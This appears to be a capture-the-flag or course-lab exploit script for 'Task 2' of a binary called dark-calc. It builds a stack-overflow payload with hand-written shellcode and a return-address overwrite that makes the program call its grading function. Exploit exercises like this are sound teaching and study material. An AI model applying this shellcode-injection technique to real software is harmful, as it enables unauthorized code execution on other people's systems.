#!/usr/bin/env python3
"""Task 2: execute shellcode living on the (fixed, executable) stack.

dark-calc runs main() on a fixed RWX mmap region, so the 16-byte
expression buffer always sits at 0x721000800fd0 and is executable.
The shellcode sets rdi = 4 (first argument) and calls grade_eval.
"""
import struct
import sys

# mov edi, 4 ; mov rax, 0x401a87 ; call rax   (14 bytes)
shellcode = bytes.fromhex("bf0400000048c7c0871a4000ffd0")

payload = shellcode
payload += b"A" * (0x18 - len(payload))                  # pad to return address
payload += struct.pack("<Q", 0x721000800fd0)            # ret -> shellcode in buffer

sys.stdout.buffer.write(payload)
